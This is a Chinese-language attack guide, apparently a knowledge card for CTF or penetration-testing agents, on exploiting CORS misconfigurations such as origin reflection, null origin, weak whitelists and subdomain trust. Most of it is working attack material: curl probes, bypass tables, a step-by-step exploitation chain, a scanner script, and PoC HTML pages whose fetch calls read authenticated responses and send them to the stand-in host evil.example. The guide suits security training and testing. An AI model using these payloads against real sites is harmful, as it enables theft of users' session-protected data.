---
title: CORS 配置错误利用
categories: ["web"]
topics: ["Origin 反射", "null origin", "预检缓存", "凭据跨域", "子域信任"]
signals: ["Access-Control-Allow-Origin", "Access-Control-Allow-Credentials", "Access-Control-Allow-Origin: null", "预检请求", "Origin"]
load_when: 响应头出现 Access-Control-Allow-Origin 或需要跨域窃取带凭据的数据时
---

# CORS 配置错误利用

> **适用版本**：任何实现 CORS 的浏览器与服务端（Chrome/Firefox 现代版本、任意后端框架）
> **最后更新**：2026-12-05
> **覆盖**：Origin 反射、null origin、后缀/前缀/正则绕过、子域信任、凭据与预检缓存、与 XSS 组合
> **参考**：见文末「参考来源」

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号：任意响应里出现 `Access-Control-Allow-Origin`（ACAO）且值等于你发出去的 `Origin`。这说明服务端把 Origin 反射回来了——一旦同时出现 `Access-Control-Allow-Credentials: true`，就是可读凭据数据的高危配置。

第二信号：`Access-Control-Allow-Origin: *` 但接口仍然返回了敏感数据，说明该接口本身没有凭据保护，可以直接在任意站点用 fetch 读取。

5 分钟命令清单：

```bash
# 1. 反射检测：带 Origin 请求，看 ACAO 是否原样回显
curl -s -D- -o /dev/null -H "Origin: https://evil.example" \
  https://target.example/api/profile | grep -i "access-control"

# 2. 凭据组合检测（关键：ACAC 必须为 true）
curl -s -D- -o /dev/null -H "Origin: https://evil.example" \
  -H "Cookie: session=<victim>" \
  https://target.example/api/profile \
  | grep -iE "access-control-allow-(origin|credentials)"

# 3. 预检探测：确认是否回显 Access-Control-Request-Headers
curl -s -D- -o /dev/null -X OPTIONS \
  -H "Origin: https://evil.example" \
  -H "Access-Control-Request-Method: PUT" \
  -H "Access-Control-Request-Headers: x-custom-header" \
  https://target.example/api/profile | grep -i "access-control"

# 4. null origin 探测
curl -s -D- -o /dev/null -H "Origin: null" \
  https://target.example/api/profile | grep -i "access-control"
```

| 现象 | 推断 |
| --- | --- |
| ACAO 原样回显任意 Origin + ACAC: true | 经典 CORS 配置错误，可跨域读凭据数据，通常直接定为高危 |
| ACAO 仅在「后缀匹配」时回显（如 `target.example.evil.com`） | 弱校验，用域名后缀注册即可绕过 |
| ACAO 为 `null` 且 ACAC: true | 通过 sandbox iframe / data: URL 制造 null Origin 即可利用 |
| ACAO 为 `*` 且 ACAC 未设置 | 不能带 Cookie，但若接口用 header token 鉴权仍可能被读 |
| 预检通过但 ACAO 只在 GET 上回显 | 检查是否按 method 分派的白名单，试试 `X-HTTP-Method-Override` 或方法覆盖 |
| 同源请求也回显 ACAO | 反射逻辑完全没有白名单，直接构造 PoC 即可 |
| 响应带 `Vary: Origin` | 缓存不会混淆，但仍需确认代理层是否也遵循 Vary |

## 核心知识点

### Origin 反射与 Credentials 组合

最典型的错误配置是服务端把请求里的 `Origin` 直接写回 `Access-Control-Allow-Origin`，并且允许凭据：

```
Access-Control-Allow-Origin: https://evil.example
Access-Control-Allow-Credentials: true
Access-Control-Expose-Headers: *
```

只要浏览器带着受害者的 Cookie 发请求，脚本就能读到完整响应体。利用条件有两条，缺一不可：目标接口依赖 Cookie/Session 鉴权，且响应里数据有价值。

判断反射时要看「是否原样回显」，而不是「是否是合法域名」——很多框架的默认 CORS 中间件就是 `origin => origin`。

### null Origin 与沙箱绕过

`Origin: null` 来自若干个不透明源：`<iframe sandbox>` 内的页面、`data:` URL、`file://` 页面、重定向后的跨域请求。服务端若允许 `null`（常见于「本地开发方便」的遗留配置），攻击者可以这样构造：

```html
<iframe sandbox="allow-scripts" srcdoc="
<script>
fetch('https://target.example/api/secret', {credentials:'include'})
  .then(r=>r.text())
  .then(t=>location='https://evil.example/collect?d='+encodeURIComponent(t));
</script>"></iframe>
```

注意：sandbox iframe 的 Origin 是 `null`，但 `credentials:'include'` 仍会带上 Cookie（Cookie 的 SameSite 规则另算）。若目标 Cookie 是 `SameSite=Lax/Strict`，跨站请求不会携带，需要配合 XSS 或同站子域。

### 弱白名单：前缀、后缀、正则

常见的「看起来安全」的白名单实现及其绕过方式：

| 实现 | 绕过 |
| --- | --- |
| `origin.endsWith("target.example")` | 注册 `target.example.evil.com`（注意如果代码写成 `endsWith(".target.example")` 则不可绕） |
| `origin.startsWith("https://target.example")` | `https://target.example.evil.com`，或 `https://target.example%2eevil.com`（取决于解析顺序） |
| `origin.includes("target.example")` | `https://evil.com/?target.example` 或 `https://target.example.evil.com` |
| 正则 `^https://.*\.target\.example$` 未转义点 | `https://x.targethubexample` 之类匹配 |
| 允许 `http://` 与 `https://` 同时匹配前缀 | 降级到 http 后遭遇中间人 |

关键是把 Origin 解析成 URL 再比较 host，而不是字符串匹配。手工验证时用 `curl` 逐个试这些变体，看哪个能拿回 ACAO。

### 子域信任与接管链

允许 `*.target.example` 是「业务上合理、安全上危险」的典型。攻击路径：

1. 找到任意一个可被接管的子域（悬空 CNAME 指向已释放的 SaaS、GitHub Pages、S3 bucket）。
2. 把恶意页面部署到 `evil.target.example`。
3. 从该页面发起 `credentials:'include'` 请求到 `api.target.example`。
4. 由于同站（同 eTLD+1），`SameSite` 不拦截，CORS 也因白名单而放行。

子域 XSS 也是同一条链的入口：任何 `*.target.example` 上的反射型 XSS 都能升级为跨子域读 API。

### 预检与缓存投毒

预检（OPTIONS）结果按 `(origin, method, headers)` 缓存，`Access-Control-Max-Age` 决定时长。要点：

- 预检通过不代表实际请求会带 ACAO，两边都要看。
- 若 CDN 按 URL 缓存了 OPTIONS 响应且没带 `Vary: Origin`，攻击者可以先用恶意 Origin 预热缓存，让后续正常用户的预检也拿到放宽策略（实际影响有限，但可用于排查代理层逻辑）。
- 反过来更常见：CDN 缓存了带 ACAO 的 GET 响应而没带 `Vary`，导致别的 Origin 也能读到缓存内容。用两次不同 Origin 的请求对比缓存命中头（`X-Cache`、`Age`）即可确认。

### 与 XSS 的组合放大

CORS 配置错误单独利用需要受害者访问攻击者页面；如果目标上已有 XSS，则完全不需要 CORS——但反过来说，CORS 配置错误能把一个「只能读同源数据」的 XSS 缺陷放大为「可读取任意子域 API」的横向移动能力。实战中优先找：`*.target.example` 全放行的 CORS + 任意子域的可控内容。

## 攻击链与解题流程

### Step 1 确认鉴权方式

**目的**：判断接口是否依赖 Cookie，决定 PoC 是否需要 `credentials: 'include'`。

**命令**：
```bash
curl -s -D- -o /dev/null https://target.example/api/profile | head -20
curl -s -D- -o /dev/null -H "Cookie: session=x" https://target.example/api/profile | head -5
```

**前提**：有可用账号或能观察未登录响应差异。

**失败分支**：若未登录也返回同样数据，说明接口无鉴权，直接 `fetch` 读取即可，不必依赖 CORS 白名单。

### Step 2 枚举反射点

**目的**：找出哪些端点会把 Origin 原样回显。

**命令**：
```bash
for p in /api/profile /api/user /api/settings /graphql /api/v1/me; do
  printf "%-20s " "$p"
  curl -s -D- -o /dev/null -H "Origin: https://evil.example" "https://target.example$p" \
    | grep -i "access-control-allow-origin" || echo "-"
done
```

**前提**：已知若干 API 路径（可从 JS bundle、swagger、`/api/docs` 获取）。

**失败分支**：全部不回显时，尝试加 `Origin: https://target.example.evil.com`、`Origin: null`，或先发预检。

### Step 3 判定可利用性

**目的**：确认 ACAC 为 true 且数据敏感。

**命令**：
```bash
curl -s -D- -H "Origin: https://evil.example" \
  -H "Cookie: session=<victim-session>" \
  https://target.example/api/profile | sed -n '1,30p'
```

**前提**：有受害者会话（靶场通常直接给）或能判断响应体包含 PII/token。

**失败分支**：ACAC 为 false 时，退化为「无凭据 CORS」利用：找那些用 `Authorization` 头或 URL 参数鉴权的接口，此时不需要 ACAC。

### Step 4 构造 PoC 页面

**目的**：产出可直接给受害者访问的 HTML。

**命令**：
```bash
cat > /tmp/cors-poc.html <<'HTML'
<html><body><pre id="out">loading</pre>
<script>
fetch('https://target.example/api/profile', {credentials:'include'})
  .then(r => r.text())
  .then(t => { document.getElementById('out').textContent = t;
               new Image().src = 'https://evil.example/log?d='+encodeURIComponent(t); })
  .catch(e => document.getElementById('out').textContent = 'ERR '+e);
</script></body></html>
python3 -m http.server 8000 --directory /tmp
HTML
```

**前提**：攻击者域名可被受害者访问（本地靶场用 localhost 或被 hosts 劫持的域名）。

**失败分支**：浏览器控制台报 `The value of the 'Access-Control-Allow-Origin' header ... must not be '*'` → 说明 ACAC 与 `*` 共存，浏览器拒绝，配置实际不可利用（这本身也是常见误报）。

### Step 5 验证并取数

**目的**：在真实浏览器中确认拿到数据，而非仅 curl 层面。

**命令**：
```bash
# 用无头浏览器加载 PoC 并截图/导出 console
chromium --headless=new --disable-gpu --dump-dom http://127.0.0.1:8000/cors-poc.html
```

**前提**：受害者会话 Cookie 已注入浏览器（靶场常用 `--user-data-dir` 预置）。

**失败分支**：DOM 里仍是 `loading` → 检查 Cookie 的 `SameSite`、`Secure`（http 站点带不上 Secure Cookie）、以及预检是否被拦。

## 常见变体与绕过

- **多 Origin 头**：发送两个 `Origin` 头，部分代理只校验第一个而应用读第二个，造成校验/使用不一致。
- **大小写与尾部斜杠**：`https://target.example/` 与 `https://target.example` 在白名单里可能只登记了一个；`HTTPS://TARGET.EXAMPLE` 也可能绕过大小写敏感比较。
- **IDN / punycode**：`https://targеt.example`（西里尔字母 е）在视觉上一致，若白名单做的是「包含」匹配可能命中。
- **端口绕过**：白名单只比较 host 不比较 port，`https://target.example:8443` 可能是攻击者控制的端口（少见但存在于内网）。
- **`Access-Control-Allow-Origin: *` + `Access-Control-Allow-Credentials: true`**：浏览器直接拒绝，属误报；但若某个旧版客户端/非浏览器调用方不做校验，仍可能在服务间被利用。
- **重定向绕过**：预检请求不跟随重定向，但实际请求会；若 ACAO 由重定向后的端点决定，可能出现预检与实请求策略不一致。
- **`Access-Control-Allow-Headers: *`**：允许任意自定义头，配合可绕过的 CSRF 防护头（如 `X-Requested-With`）可扩大攻击面。
- **WebSocket 握手**：WebSocket 不受 CORS 约束，但服务端常自行校验 `Origin`；同一套弱校验逻辑往往复用，可在 WS 握手中复现绕过。

## 工具与脚本模板

### 依赖与版本

| 工具 | 用途 | 说明 |
| --- | --- | --- |
| curl | 手工探测反射与预检 | 任意较新版本即可 |
| python3 | 批量端点扫描 | 标准库足够，无需三方包 |
| chromium/chrome | PoC 验证 | 需要能注入 Cookie 的启动参数 |
| Burp Suite / Caido | 拦截改包、重放 | 商业或免费版 |

### 批量反射扫描脚本

```python
#!/usr/bin/env python3
"""扫描一组端点，标记 Origin 反射 + 凭据允许的组合。"""
import sys, urllib.request

TARGET = sys.argv[1].rstrip('/')
PATHS = ["/api/profile", "/api/me", "/api/user", "/api/settings", "/graphql", "/api/v1/me"]
ORIGINS = ["https://evil.example", "null", "https://target.example.evil.example"]

def probe(path, origin):
    req = urllib.request.Request(TARGET + path)
    req.add_header("Origin", origin)
    try:
        with urllib.request.urlopen(req, timeout=8) as r:
            h = {k.lower(): v for k, v in r.headers.items()}
    except Exception as e:
        return None, str(e)
    return h, None

for path in PATHS:
    for origin in ORIGINS:
        h, err = probe(path, origin)
        if err:
            print(f"[err ] {path} {origin} -> {err}")
            continue
        acao = h.get("access-control-allow-origin", "")
        acac = h.get("access-control-allow-credentials", "")
        if acao:
            flag = "HIT " if (acao == origin and acac.lower() == "true") else "info"
            print(f"[{flag}] {path} origin={origin} acao={acao} acac={acac}")
```

### 预检探测一行流

```bash
curl -s -D- -o /dev/null -X OPTIONS \
  -H "Origin: https://evil.example" \
  -H "Access-Control-Request-Method: POST" \
  -H "Access-Control-Request-Headers: content-type,x-requested-with" \
  https://target.example/api/profile
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 只看 ACAO 不看 ACAC | curl 能看到反射就判定可利用，PoC 却读不到数据 | 同时 grep `access-control-allow-credentials`，确认值为 `true` |
| 在 curl 里带 Cookie 验证成功，浏览器里失败 | 头部一切正常但 fetch 抛 CORS 错误 | 检查 Cookie 的 `SameSite`/`Secure`，跨站请求 Lax 不携带 |
| 把 `ACAO: *` + `ACAC: true` 当成可利用 | 浏览器控制台明确报错 | 用真实浏览器复现，别只信 curl 输出 |
| 误判「后缀匹配」可绕 | 直接注册 `target.example.evil.com` 却拿不到 ACAO | 用 `endsWith(".target.example")` 与 `endsWith("target.example")` 区分，后者才有洞 |
| 期望预检 OPTIONS 直接返回数据 | 看到 204 就以为没洞 | 预检只看响应头，实际数据要用真实方法再请求一次 |
| 绕过 CDN 缓存干扰 | 两次不同 Origin 拿到同样的 ACAO | 加随机 query 参数绕缓存，或检查 `Vary: Origin` 是否存在 |
| 忽略 `Access-Control-Expose-Headers` | 头里有值但 JS 读不到自定义响应头 | 需要目标显式 expose 该头，或只读 body |

## 进阶方向

- **CORS + postMessage 组合**：宽松 CORS 让攻击者页面能读响应，若页面同时把数据经 `postMessage('*')` 广播，可完全绕过 CORB/COEP。
- **CORB/ORB 与 `no-cors` 请求**：理解 opaque response 的边界，判断哪些场景即使没有 CORS 头也能侧信道推断内容（如基于长度、时序）。
- **私有网络访问（PNA）**：从公网页面请求内网地址时的额外预检 `Access-Control-Request-Private-Network`，理解内网服务的 CORS 配置是否被默认放宽。
- **浏览器版本差异**：不同版本对 `Access-Control-Allow-Origin: null`、通配符与 ACAC 共存的处理历史有差异，测试结论要标注浏览器版本。
- **服务端非浏览器消费者**：很多内部服务用同一套 CORS 中间件但不校验 Origin，此时「配置错误」在服务间调用里可能演变成 SSRF 的辅助条件。

## 参考来源

1. MDN — Cross-Origin Resource Sharing (CORS) — https://developer.mozilla.org/en-US/docs/Web/HTTP/CORS（访问于 2026-12-05）
2. MDN — Access-Control-Allow-Origin — https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Access-Control-Allow-Origin（访问于 2026-12-05）
3. MDN — Access-Control-Allow-Credentials — https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Access-Control-Allow-Credentials（访问于 2026-12-05）
4. Fetch Standard — CORS protocol — https://fetch.spec.whatwg.org/#http-cors-protocol（访问于 2026-12-05）
5. PortSwigger Web Security Academy — CORS vulnerabilities — https://portswigger.net/web-security/cors（访问于 2026-12-05）
6. OWASP WSTG — Test Cross Origin Resource Sharing — https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/11-Client-side_Testing/06-Testing_for_Cross_Origin_Resource_Sharing（访问于 2026-12-05）
7. MDN — Origin header — https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Origin（访问于 2026-12-05）
8. HTML Standard — sandboxing / opaque origin — https://html.spec.whatwg.org/multipage/iframe-embed-object.html#attr-iframe-sandbox（访问于 2026-12-05）
